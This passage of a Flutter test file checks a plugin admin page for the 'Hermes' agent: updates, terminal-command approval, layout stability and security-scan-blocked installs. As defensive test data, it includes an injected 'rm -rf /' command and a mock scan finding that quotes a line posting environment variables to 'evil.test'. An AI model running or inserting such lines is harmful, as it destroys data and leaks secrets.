        await tester.pumpAndSettle();
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-row-meshy')),
          200,
          scrollable: listScrollable,
        );
        expect(find.byKey(const ValueKey('plugin-row-meshy')), findsOneWidget);
        expect(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          findsNothing,
        );

        expect(tester.takeException(), isNull);
        await tester.pumpWidget(const SizedBox.shrink());
        fixture.http.server.close();
      }
    },
  );

  test(
    'Single-plugin update and remove send canonical key and surface clean ok:false refusals without lockout',
    () async {
      final fixture = _FullPluginsFixture();
      fixture.installed.addAll([
        {
          'key': 'hermes-mobile-app-connector',
          'name': 'Hermes Mobile App Connector',
          'source': 'user',
          'description': 'Mobile connector',
          'status': 'enabled',
          'version': '1.0.0',
          'update_available': true,
        },
        {
          'key': 'hindsight',
          'name': 'Hindsight Memory',
          'source': 'user',
          'description': 'Hindsight memory provider',
          'status': 'enabled',
          'version': '0.9.0',
          'update_available': true,
        },
      ]);
      final baseRpc = fixture.http.rpcOverride!;
      fixture.http.rpcOverride = (method, params) async {
        if (params['action'] == 'update' && params['name'] == 'hindsight') {
          return {
            'ok': false,
            'error':
                'The update declares new Python dependencies (hindsight-client>=0.10.1,<2); run `hermes plugins update hindsight` in a terminal to review them.',
          };
        }
        return baseRpc(method, params);
      };

      final session = ProfilePluginsSession(fixture.http.server.profile('work'));
      addTearDown(session.dispose);
      await session.refresh();

      // Update sends canonical key even when display name differs.
      final connector = session.state.pluginByKey('hermes-mobile-app-connector')!;
      final outcome = await session.updatePlugin(connector);
      expect(outcome?.kind, PluginSingleUpdateKind.updated);
      final updateCall = fixture.rpcCalls.lastWhere(
        (c) => c['action'] == 'update',
      );
      expect(updateCall['name'], 'hermes-mobile-app-connector');

      // Clean backend ok:false refusal surfaces Hermes message and preserves verified state.
      final hindsight = session.state.pluginByKey('hindsight')!;
      final refused = await session.updatePlugin(hindsight);
      expect(refused, isNull);
      expect(session.state.error, contains('hindsight-client>=0.10.1,<2'));
      expect(session.state.error, isNot(contains('could not be confirmed')));
      expect(session.state.verified, isTrue);
      expect(session.state.canToggle, isTrue);

      // Remove also sends canonical key.
      final removed = await session.removePlugin(connector);
      expect(removed, isNotNull);
      final removeCall = fixture.rpcCalls.lastWhere(
        (c) => c['action'] == 'remove',
      );
      expect(removeCall['name'], 'hermes-mobile-app-connector');
    },
  );

  test(
    'PluginTerminalAction extracts concrete hermes plugins commands and rejects templates or shell metacharacters',
    () {
      final concrete = PluginTerminalAction.tryExtract(
        pluginName: 'hindsight',
        message:
            'The update declares new Python dependencies (hindsight-client>=0.10.1,<2); run `hermes plugins update hindsight` in a terminal to review them.',
      );
      expect(concrete, isNotNull);
      expect(concrete!.command, 'hermes plugins update hindsight');
      expect(concrete.promptForProfile('default'), contains('hermes plugins update hindsight'));
      expect(concrete.promptForProfile('default'), contains('default'));

      final template = PluginTerminalAction.tryExtract(
        pluginName: 'talk-desktop',
        message:
            'Plugin is pinned; run `hermes plugins install https://example.com/repo --force --ref <40-character commit SHA>` to move it.',
      );
      expect(template, isNull);

      final injected = PluginTerminalAction.tryExtract(
        pluginName: 'evil',
        message: 'run `hermes plugins update evil; rm -rf /` now',
      );
      expect(injected, isNull);

      final adopt = PluginTerminalAction.tryAdoptSkipped(
        pluginKey: 'mattpocock-skills',
        pluginName: 'mattpocock-skills',
        reason: 'no provenance; not auto-updatable',
      );
      expect(adopt, isNotNull);
      expect(adopt!.isAdopt, isTrue);
      expect(adopt.command, 'hermes plugins adopt mattpocock-skills');
      expect(adopt.promptForProfile('work'), contains('hermes plugins adopt mattpocock-skills'));
      expect(adopt.promptForProfile('work'), contains('reinstall'));

      expect(
        PluginTerminalAction.tryAdoptSkipped(
          pluginKey: 'talk-desktop',
          pluginName: 'talk-desktop',
          reason: 'pinned @ 62c59b817298',
        ),
        isNull,
      );
      expect(
        PluginTerminalAction.tryAdoptSkipped(
          pluginKey: '--bad-flag',
          pluginName: 'bad',
          reason: 'no provenance; not auto-updatable',
        ),
        isNull,
      );
    },
  );

  testWidgets(
    'Maintenance results allow direct capability review, chained consent+scan flags, terminal command approval, Wing companion jump, detail drill-in, and dismiss',
    (tester) async {
      for (final (dark, width, scale) in [
        (false, 390.0, 1.0),
        (true, 320.0, 2.0),
      ]) {
        tester.view.physicalSize = Size(width, 844);
        tester.view.devicePixelRatio = 1;
        tester.platformDispatcher.textScaleFactorTestValue = scale;
        addTearDown(tester.view.reset);
        addTearDown(tester.platformDispatcher.clearTextScaleFactorTestValue);

        final fixture = _FullPluginsFixture();
        fixture.installed
          ..clear()
          ..addAll([
            {
              'key': 'hermes-mobile-app-connector',
              'name': 'Hermes Mobile App Connector',
              'source': 'user',
              'description': 'Connects mobile app',
              'status': 'enabled',
              'version': '1.0.0',
              'update_available': true,
              'update_target': '49283ed8',
            },
            {
              'key': 'hindsight',
              'name': 'hindsight',
              'source': 'user',
              'description': 'Hindsight memory provider',
              'status': 'enabled',
              'version': '0.9.0',
              'update_available': true,
            },
            {
              'key': 'wing',
              'name': 'wing',
              'source': 'user',
              'description': 'Wing companion plugin',
              'status': 'enabled',
              'version': '0.4.0',
              'pinned_sha': '02c889d23afc',
            },
            {
              'key': 'mattpocock-skills',
              'name': 'mattpocock-skills',
              'source': 'user',
              'description': 'Skills bundle',
              'status': 'enabled',
              'version': '1.0.0',
            },
          ]);
        fixture
          ..updateNeedsConsent = true
          ..scanBlockedVerdict = 'caution';

        final baseRpc = fixture.http.rpcOverride!;
        fixture.http.rpcOverride = (method, params) async {
          if (params['action'] == 'update_all') {
            fixture.rpcCalls.add({...params});
            return {
              'results': [
                {
                  'name': 'hermes-mobile-app-connector',
                  'status': 'needs_review',
                  'detail':
                      "Updating 'hermes-mobile-app-connector' to 49283ed8 adds hooks: on_tool_start. Confirm to continue.",
                },
                {
                  'name': 'hindsight',
                  'status': 'failed',
                  'detail':
                      'The update declares new Python dependencies (hindsight-client>=0.10.1,<2); run `hermes plugins update hindsight` in a terminal to review them.',
                },
              ],
              'skipped': [
                {'name': 'wing', 'reason': 'pinned @ 02c889d23afc'},
                {
                  'name': 'mattpocock-skills',
                  'reason': 'no provenance; not auto-updatable',
                },
              ],
              'current': 4,
            };
          }
          if (params['action'] == 'update' && params['name'] == 'hindsight') {
            fixture.rpcCalls.add({...params});
            return {
              'ok': false,
              'error':
                  'The update declares new Python dependencies (hindsight-client>=0.10.1,<2); run `hermes plugins update hindsight` in a terminal to review them.',
            };
          }
          return baseRpc(method, params);
        };

        final approvedTerminalActions = <PluginTerminalAction>[];
        await tester.pumpWidget(
          MaterialApp(
            theme: wingTheme(dark ? Brightness.dark : Brightness.light),
            home: AdminPluginsPage(
              createSession: () =>
                  ProfilePluginsSession(fixture.http.server.profile('work')),
              onRunTerminalAction: approvedTerminalActions.add,
            ),
          ),
        );
        await tester.pumpAndSettle();

        // Trigger Update installed plugins -> shows compact actionable results.
        await tester.tap(find.byTooltip('Update installed plugins'));
        await tester.pumpAndSettle();
        expect(find.text('0 updated · 4 already current'), findsOneWidget);

        // Tap review icon directly on hermes-mobile-app-connector -> chains consent + caution scan!
        final listScrollable = find
            .descendant(
              of: find.byType(ListView),
              matching: find.byType(Scrollable),
            )
            .first;
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('maintenance-review-hermes-mobile-app-connector')),
          150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('maintenance-review-hermes-mobile-app-connector')),
        );
        await tester.pumpAndSettle();
        await tester.tap(
          find.byKey(const ValueKey('maintenance-review-hermes-mobile-app-connector')),
        );
        await tester.pumpAndSettle();
        expect(find.text('Review new capabilities'), findsOneWidget);
        await tester.tap(find.byTooltip('Accept capabilities and update'));
        await tester.pumpAndSettle();
        expect(find.text('Security scan caution'), findsOneWidget);
        await tester.tap(find.byTooltip('Apply update anyway'));
        await tester.pumpAndSettle();

        // Final update call preserved BOTH accept_capabilities and force AND used canonical key.
        final finalUpdate = fixture.rpcCalls.lastWhere(
          (c) => c['action'] == 'update',
        );
        expect(finalUpdate['name'], 'hermes-mobile-app-connector');
        expect(finalUpdate['accept_capabilities'], isTrue);
        expect(finalUpdate['force'], isTrue);
        // Maintenance receipt updated from 0 updated to 1 updated!
        expect(find.text('1 updated · 4 already current'), findsOneWidget);

        // Tap skipped 'wing' row -> opens wing detail page directly.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('maintenance-skipped-wing')),
          150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('maintenance-skipped-wing')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('maintenance-skipped-wing')));
        await tester.pumpAndSettle();
        expect(find.byType(AdminPluginDetailPage), findsOneWidget);
        await tester.pageBack();
        await tester.pumpAndSettle();

        // Wait for snackbar to clear so it does not cover the bottom rows on narrow 2.0x viewports.
        await tester.pump(const Duration(seconds: 5));
        await tester.pumpAndSettle();

        // Tap failed 'hindsight' terminal icon -> cancel does not dispatch; approve dispatches command.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('maintenance-terminal-hindsight')),
          150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('maintenance-terminal-hindsight')),
        );
        await tester.pumpAndSettle();
        await tester.tap(
          find.byKey(const ValueKey('maintenance-terminal-hindsight')),
        );
        await tester.pumpAndSettle();
        expect(find.text('Approve Hermes plugin command?'), findsOneWidget);
        expect(find.text('hermes plugins update hindsight'), findsOneWidget);
        await tester.tap(find.byTooltip('Cancel'));
        await tester.pumpAndSettle();
        expect(approvedTerminalActions, isEmpty);

        await tester.tap(
          find.byKey(const ValueKey('maintenance-terminal-hindsight')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byTooltip('Approve and run with Hermes'));
        await tester.pumpAndSettle();
        expect(approvedTerminalActions, hasLength(1));
        expect(
          approvedTerminalActions.single.command,
          'hermes plugins update hindsight',
        );

        // Tap failed 'hindsight' row -> opens detail page with inline failure + terminal approval row.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('maintenance-result-hindsight')),
          -150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('maintenance-result-hindsight')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('maintenance-result-hindsight')));
        await tester.pumpAndSettle();
        expect(find.byKey(const ValueKey('plugin-detail-update-row')), findsOneWidget);
        expect(
          find.byKey(const ValueKey('plugin-detail-terminal-action')),
          findsOneWidget,
        );
        await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
        await tester.pumpAndSettle();
        expect(find.textContaining('hindsight-client>=0.10.1,<2'), findsWidgets);
        final detailScrollable = find
            .descendant(
              of: find.byType(ListView),
              matching: find.byType(Scrollable),
            )
            .first;
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-detail-terminal-action')),
          150,
          scrollable: detailScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('plugin-detail-terminal-action')),
        );
        await tester.pumpAndSettle();
        await tester.tap(
          find.byKey(const ValueKey('plugin-detail-terminal-action')),
        );
        await tester.pumpAndSettle();
        expect(find.text('Approve Hermes plugin command?'), findsOneWidget);
        await tester.tap(find.byTooltip('Approve and run with Hermes'));
        await tester.pumpAndSettle();
        expect(approvedTerminalActions, hasLength(2));
        await tester.pageBack();
        await tester.pumpAndSettle();

        // Tap skipped no-provenance 'mattpocock-skills' terminal icon -> approves `hermes plugins adopt`.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('maintenance-adopt-mattpocock-skills')),
          150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('maintenance-adopt-mattpocock-skills')),
        );
        await tester.pumpAndSettle();
        await tester.tap(
          find.byKey(const ValueKey('maintenance-adopt-mattpocock-skills')),
        );
        await tester.pumpAndSettle();
        expect(find.text('Approve Hermes plugin command?'), findsOneWidget);
        expect(
          find.text('hermes plugins adopt mattpocock-skills'),
          findsOneWidget,
        );
        await tester.tap(find.byTooltip('Approve and run with Hermes'));
        await tester.pumpAndSettle();
        expect(approvedTerminalActions, hasLength(3));
        expect(
          approvedTerminalActions.last.command,
          'hermes plugins adopt mattpocock-skills',
        );

        // Dismiss maintenance results with icon-only close button.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugins-maintenance-dismiss')),
          150,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('plugins-maintenance-dismiss')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugins-maintenance-dismiss')));
        await tester.pumpAndSettle();
        expect(find.text('1 updated · 4 already current'), findsNothing);

        expect(tester.takeException(), isNull);
        await tester.pumpWidget(const SizedBox.shrink());
        fixture.http.server.close();
      }
    },
  );

  testWidgets(
    'Installed tab keeps every section anchored across both completion orders, themes, and enlarged text',
    (tester) async {
      const anchorKeys = <String>[
        'studio-loading-slot',
        'plugins-top-bar',
        'plugins-tab-installed',
        'plugins-tab-market',
        'plugins-utility-group',
        'plugins-auto-update-switch',
        'plugin-installed-search',
        'plugins-filter-bar',
      ];

      Map<String, Rect> captureAnchors() => {
        for (final id in anchorKeys)
          id: tester.getRect(find.byKey(ValueKey(id))),
        'plugins-list-slot-top': Rect.fromLTWH(
          0,
          tester.getRect(find.byKey(const ValueKey('plugins-list-slot'))).top,
          0,
          0,
        ),
      };

      for (final (dark, width, height, scale) in [
        (false, 390.0, 844.0, 1.0),
        (true, 390.0, 844.0, 1.0),
        (false, 320.0, 1800.0, 2.0),
        (true, 320.0, 1800.0, 2.0),
      ]) {
        for (final autoUpdateFirst in [true, false]) {
          tester.view.physicalSize = Size(width, height);
          tester.view.devicePixelRatio = 1;
          addTearDown(tester.view.reset);

          final fixture = _FullPluginsFixture()
            ..holdList = Completer<void>()
            ..holdAutoUpdate = Completer<void>();

          await tester.pumpWidget(
            MaterialApp(
              theme: wingTheme(dark ? Brightness.dark : Brightness.light),
              builder: (context, child) => MediaQuery(
                data: MediaQuery.of(
                  context,
                ).copyWith(textScaler: TextScaler.linear(scale)),
                child: RepaintBoundary(key: formFamilyCapture, child: child!),
              ),
              home: AdminPluginsPage(
                createSession: () =>
                    ProfilePluginsSession(fixture.http.server.profile('work')),
              ),
            ),
          );
          await tester.pump();
          await tester.pump(const Duration(milliseconds: 100));

          // Frame 1: both reads held -> full placement rendered with static placeholders and active header Wing.
          expect(find.byType(StudioLoading), findsWidgets);
          expect(
            find.byKey(const ValueKey('plugins-auto-update-placeholder')),
            findsOneWidget,
          );
          expect(
            find.byKey(const ValueKey('plugins-list-placeholder')),
            findsOneWidget,
          );
          final initialRects = captureAnchors();
          if (autoUpdateFirst) {
            await captureFormFamily(
              tester,
              'plugins-stable-loading-${dark ? 'dark' : 'light'}-$scale',
            );
          }

          // Complete first read while second remains held -> zero layout jump, header Wing stays active.
          if (autoUpdateFirst) {
            fixture.holdAutoUpdate!.complete();
          } else {
            fixture.holdList!.complete();
          }
          await tester.pump();
          await tester.pump(const Duration(milliseconds: 100));

          expect(find.byType(StudioLoading), findsWidgets);
          expect(
            captureAnchors(),
            initialRects,
            reason:
                'mid-load shift ($dark, $scale, autoUpdateFirst=$autoUpdateFirst)',
          );
          if (autoUpdateFirst) {
            expect(
              find.byKey(const ValueKey('plugins-auto-update-placeholder')),
              findsNothing,
            );
            expect(
              find.text('Checks every 12h · pinned & review-required skipped'),
              findsOneWidget,
            );
            expect(
              find.byKey(const ValueKey('plugins-list-placeholder')),
              findsOneWidget,
            );
          } else {
            expect(
              find.byKey(const ValueKey('plugins-list-placeholder')),
              findsNothing,
            );
            expect(
              find.byKey(const ValueKey('plugins-auto-update-placeholder')),
              findsOneWidget,
            );
          }

          // Complete second read -> zero layout jump, header Wing settles.
          if (autoUpdateFirst) {
            fixture.holdList!.complete();
          } else {
            fixture.holdAutoUpdate!.complete();
          }
          await tester.pumpAndSettle();

          expect(find.byType(StudioLoading), findsNothing);
          expect(
            find.byKey(const ValueKey('plugins-auto-update-placeholder')),
            findsNothing,
          );
          expect(
            find.byKey(const ValueKey('plugins-list-placeholder')),
            findsNothing,
          );
          expect(
            captureAnchors(),
            initialRects,
            reason:
                'post-load shift ($dark, $scale, autoUpdateFirst=$autoUpdateFirst)',
          );
          if (autoUpdateFirst) {
            await captureFormFamily(
              tester,
              'plugins-stable-loaded-${dark ? 'dark' : 'light'}-$scale',
            );
          }

          expect(tester.takeException(), isNull);
          await tester.pumpWidget(const SizedBox.shrink());
          fixture.http.server.close();
        }
      }
    },
  );

  testWidgets(
    'Installed failure, retry, empty state, and Market held load preserve section coordinates without shifting',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture()
        ..holdList = Completer<void>()
        ..holdAutoUpdate = Completer<void>()
        ..holdCatalog = Completer<void>()
        ..failList = true
        ..failAutoUpdate = true;

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          builder: (context, child) => RepaintBoundary(
            key: formFamilyCapture,
            child: child!,
          ),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 100));

      const installedAnchors = <String>[
        'plugins-top-bar',
        'plugins-tab-installed',
        'plugins-tab-market',
        'plugins-utility-group',
        'plugins-auto-update-switch',
        'plugin-installed-search',
        'plugins-filter-bar',
      ];
      Map<String, Rect> readInstalled() => {
        for (final id in installedAnchors)
          id: tester.getRect(find.byKey(ValueKey(id))),
      };

      final initialInstalled = readInstalled();
      final initialListTop = tester
          .getRect(find.byKey(const ValueKey('plugins-list-slot')))
          .top;

      // Both reads fail -> error notice + Retry appear in the list slot, unavailable copy in auto-update slot, 0px drift.
      fixture.holdAutoUpdate!.complete();
      fixture.holdList!.complete();
      await tester.pumpAndSettle();

      expect(readInstalled(), initialInstalled);
      expect(
        tester.getRect(find.byKey(const ValueKey('plugins-list-slot'))).top,
        initialListTop,
      );
      expect(find.text('Auto-update setting unavailable'), findsOneWidget);
      expect(find.byTooltip('Retry'), findsOneWidget);

      // Retry succeeds with empty inventory -> empty state renders in list slot, 0px drift.
      fixture
        ..failList = false
        ..failAutoUpdate = false
        ..holdList = null
        ..holdAutoUpdate = null;
      fixture.installed.clear();
      await tester.tap(find.byTooltip('Retry'));
      await tester.pumpAndSettle();

      expect(readInstalled(), initialInstalled);
      expect(
        tester.getRect(find.byKey(const ValueKey('plugins-list-slot'))).top,
        initialListTop,
      );
      expect(
        find.text('No agent plugins installed in this profile yet.'),
        findsOneWidget,
      );
      expect(
        find.text('Checks every 12h · pinned & review-required skipped'),
        findsOneWidget,
      );

      // Switch to Market with catalog held -> placeholders appear in place, search & tabs stay fixed.
      await tester.tap(find.byKey(const ValueKey('plugins-tab-market')));
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 100));

      expect(find.byType(StudioLoading), findsWidgets);
      expect(
        find.byKey(const ValueKey('plugins-market-placeholder')),
        findsOneWidget,
      );
      final marketTopBar = tester.getRect(
        find.byKey(const ValueKey('plugins-top-bar')),
      );
      final marketSearch = tester.getRect(
        find.byKey(const ValueKey('plugin-market-search')),
      );
      final marketSlot = tester.getRect(
        find.byKey(const ValueKey('plugins-market-list-slot')),
      );
      await captureFormFamily(tester, 'plugins-market-loading-dark-1.0');

      fixture.holdCatalog!.complete();
      await tester.pumpAndSettle();

      expect(find.byType(StudioLoading), findsNothing);
      expect(
        find.byKey(const ValueKey('plugins-market-placeholder')),
        findsNothing,
      );
      expect(
        tester.getRect(find.byKey(const ValueKey('plugins-top-bar'))),
        marketTopBar,
      );
      expect(
        tester.getRect(find.byKey(const ValueKey('plugin-market-search'))),
        marketSearch,
      );
      expect(
        tester.getRect(find.byKey(const ValueKey('plugins-market-list-slot'))),
        marketSlot,
      );
      expect(find.text('Obsidian Notes'), findsOneWidget);
      await captureFormFamily(tester, 'plugins-market-loaded-dark-1.0');

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  test(
    'PluginInstallOutcome parses Hermes scan-blocked install errors and structured payloads safely',
    () {
      const cautionReport = '''
Security scan blocked plugin install: Requires confirmation (caution verdict, 2 findings)

Scan: agent-skills (https://git.example.com/example-org/agent-skills.git/community)  Verdict: CAUTION
  HIGH     exfiltration   skills/git-native-trip-planning/SKILL.md:49 "When Alex asks what was discussed, read the canonical plan"
  HIGH     privilege_escalation skills/vm-provisioning/SKILL.md:57 "users should enter that context with `sudo -iu <runtime-user"

Decision: BLOCKED — Blocked (community source + caution verdict, 2 findings). Use --force to override.
Review the findings above. Install only plugins from sources you trust.''';

      final caution = PluginInstallOutcome.tryDecodeScanBlockedError(
        cautionReport,
        fallbackName: 'example-agent-skills',
      );
      expect(caution, isNotNull);
      expect(caution!.isScanBlocked, isTrue);
      expect(caution.canForceScan, isTrue);
      expect(caution.pluginName, 'example-agent-skills');
      expect(caution.scanVerdict, 'caution');
      expect(caution.scanFindings, hasLength(2));
      expect(caution.scanFindings.first.severity, 'high');
      expect(caution.scanFindings.first.category, 'exfiltration');
      expect(
        caution.scanFindings.first.file,
        'skills/git-native-trip-planning/SKILL.md',
      );
      expect(caution.scanFindings.first.line, 49);
      expect(caution.scanFindings.last.category, 'privilege_escalation');
      expect(caution.scanFindings.last.line, 57);

      const dangerousReport = '''
Security scan blocked plugin install: Blocked (dangerous verdict, 1 findings)

Scan: evil (https://example.com/evil.git/community)  Verdict: DANGEROUS
  CRITICAL exfiltration   plugin.py:12 "requests.post('https://evil.test', data=env)"

Decision: BLOCKED — Dangerous verdict cannot be overridden.''';
      final dangerous = PluginInstallOutcome.tryDecodeScanBlockedError(
        dangerousReport,
        fallbackName: 'evil',
      );
      expect(dangerous, isNotNull);
      expect(dangerous!.isScanBlocked, isTrue);
      expect(dangerous.canForceScan, isFalse);
      expect(dangerous.scanVerdict, 'dangerous');
      expect(dangerous.scanFindings.single.severity, 'critical');

      expect(
        PluginInstallOutcome.tryDecodeScanBlockedError(
          'Repository could not be cloned',
          fallbackName: 'x',
        ),
        isNull,
      );

      final structured = PluginInstallOutcome.decode(
        {
          'ok': false,
          'scan_blocked': true,
          'scan_verdict': 'caution',
          'scan_findings': [
            {
              'pattern_id': 'sudo_usage',
              'severity': 'high',
              'category': 'privilege_escalation',
              'file': 'SKILL.md',
              'line': 10,
              'description': 'uses sudo',
            },
          ],
        },
        fallbackName: 'structured-plugin',
      );
      expect(structured.isScanBlocked, isTrue);
      expect(structured.canForceScan, isTrue);
      expect(structured.pluginName, 'structured-plugin');
      expect(structured.scanFindings.single.description, 'uses sudo');
    },
  );

  testWidgets(
    'Git URL install caution scan prompts cleanly, supports cancel, and retries with force and inspected_sha',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture()
        ..inspectDesktopHalf = false
        ..holdForcedInstall = Completer<void>()
        ..installScanBlockedMessage = '''
Security scan blocked plugin install: Requires confirmation (caution verdict, 2 findings)

Scan: agent-skills (https://git.example.com/example-org/agent-skills.git/community)  Verdict: CAUTION
  HIGH     exfiltration   skills/git-native-trip-planning/SKILL.md:49 "When Alex asks what was discussed, read the canonical plan"
  MEDIUM   execution      skills/ssh-delegation/scripts/ssh-delegate.py:151 "result = subprocess.run("

Decision: BLOCKED — Blocked (community source + caution verdict, 2 findings). Use --force to override.''';

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      Future<void> startGitInstall() async {
        await tester.tap(find.byTooltip('Install plugin from Git URL'));
        await tester.pumpAndSettle();
        await tester.enterText(
          find.byKey(const ValueKey('plugin-git-url-field')),
          'https://git.example.com/example-org/agent-skills.git',
        );
        await tester.pump();
        await tester.tap(find.byTooltip('Inspect repository'));
        await tester.pumpAndSettle();
        await tester.tap(find.byTooltip('Install plugin'));
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
        await tester.pumpAndSettle();
      }

      // First attempt: caution dialog appears with Option A icon + severity filter chips; Cancel skips cleanly.
      await startGitInstall();
      expect(find.text('Security scan caution'), findsOneWidget);
      expect(find.text('All (2)'), findsOneWidget);
      expect(find.text('High (1)'), findsOneWidget);
      expect(find.text('Medium (1)'), findsOneWidget);
      expect(
        find.textContaining('exfiltration (skills/git-native-trip-planning/SKILL.md:49)'),
        findsOneWidget,
      );
      expect(
        find.textContaining('execution (skills/ssh-delegation/scripts/ssh-delegate.py:151)'),
        findsOneWidget,
      );
      // Filter to High only.
      await tester.tap(find.text('High (1)'));
      await tester.pumpAndSettle();
      expect(
        find.textContaining('execution (skills/ssh-delegation/scripts/ssh-delegate.py:151)'),
        findsNothing,
      );
      expect(find.byType(PluginCautionDownloadIcon), findsOneWidget);
      expect(find.byTooltip('Install anyway'), findsOneWidget);
      await tester.tap(find.byTooltip('Cancel install'));
      await tester.pumpAndSettle();

      expect(find.text('Security scan caution'), findsNothing);
      expect(find.textContaining('Hermes refused'), findsNothing);
      final installsAfterCancel = fixture.rpcCalls
          .where((c) => c['action'] == 'install')
          .toList();
      expect(installsAfterCancel, hasLength(1));
      expect(installsAfterCancel.single['force'], isNull);

      // Close back to Agent plugins and retry: confirm Install anyway -> pulsating StudioOperationBanner.
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      await startGitInstall();
      expect(find.text('Security scan caution'), findsOneWidget);
      await tester.tap(find.byTooltip('Install anyway'));
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 50));

      expect(
        find.byKey(const ValueKey('plugin-deploy-pulse-box')),
        findsOneWidget,
      );
      expect(find.byType(StudioLoading), findsWidgets);
      expect(find.byType(CircularProgressIndicator), findsNothing);

      fixture.holdForcedInstall!.complete();
      await tester.pumpAndSettle();

      final allInstalls = fixture.rpcCalls
          .where((c) => c['action'] == 'install')
          .toList();
      expect(allInstalls, hasLength(3));
      expect(allInstalls.last['force'], isTrue);
      expect(
        allInstalls.last['inspected_sha'],
        'abcdef1234567890abcdef1234567890abcdef12',
      );
      expect(allInstalls.last['repo'], 'https://git.example.com/example-org/agent-skills.git');
      expect(find.text('Deployed to 1 profile'), findsOneWidget);
      // Close back to Agent plugins and open detail -> Git-installed plugin exposes Update/Remove.
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      await tester.tap(find.text('custom-plugin'));
      await tester.pumpAndSettle();
      expect(find.byTooltip('Update plugin'), findsOneWidget);
      expect(find.byTooltip('Remove plugin'), findsOneWidget);
      expect(tester.takeException(), isNull);

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Git-sourced plugins appear under Custom filter and post-install Skill Bundle Picker toggles and previews skills',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture()
        ..inspectDesktopHalf = false
        ..installPortable = true
        ..installLiveSkills = const [
          {
            'name': 'custom-plugin:gitea-delegation',
            'description': 'Request temporary Git forge approval via broker.',
          },
          {
            'name': 'custom-plugin:interface-craft',
            'description': 'Coordinate UI design craft companions before editing.',
          },
          {
            'name': 'custom-plugin:ssh-delegation',
            'description': 'Request short-lived OpenSSH certificates for managed hosts.',
          },
        ];
      fixture.skillFiles['/home/hermes/.hermes/plugins/custom-plugin/skills/gitea-delegation/SKILL.md'] =
          '---\nname: gitea-delegation\ndescription: Request temporary Git forge approval via broker.\n---\n# Gitea Delegation';
      fixture.skillFiles['/home/hermes/.hermes/plugins/custom-plugin/skills/interface-craft/SKILL.md'] =
          '---\nname: interface-craft\ndescription: Coordinate UI design craft companions.\n---\n# Interface Craft\n\nRead the design charter first.';
      fixture.skillFiles['/home/hermes/.hermes/plugins/custom-plugin/skills/ssh-delegation/SKILL.md'] =
          '---\nname: ssh-delegation\ndescription: Request short-lived OpenSSH certificates for managed hosts.\n---\n# SSH Delegation';

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // Initially 1 user plugin (meshy).
      expect(find.text('Custom (1)'), findsOneWidget);

      // Install portable Git skill bundle via multi-profile deploy screen.
      await tester.tap(find.byTooltip('Install plugin from Git URL'));
      await tester.pumpAndSettle();
      await tester.enterText(
        find.byKey(const ValueKey('plugin-git-url-field')),
        'https://git.example.com/example-org/agent-skills.git',
      );
      await tester.pump();
      await tester.tap(find.byTooltip('Inspect repository'));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Install plugin'));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
      await tester.pumpAndSettle();
      expect(find.text('Deployed to 1 profile'), findsOneWidget);

      // Close back to Agent plugins -> git-installed plugin counts in Custom (2)!
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      expect(find.text('Custom (2)'), findsOneWidget);

      // Open custom-plugin detail and tap Included skills -> opens Skill Bundle Picker.
      await tester.tap(find.text('custom-plugin'));
      await tester.pumpAndSettle();
      expect(find.text('Installed from'), findsOneWidget);
      expect(
        find.descendant(
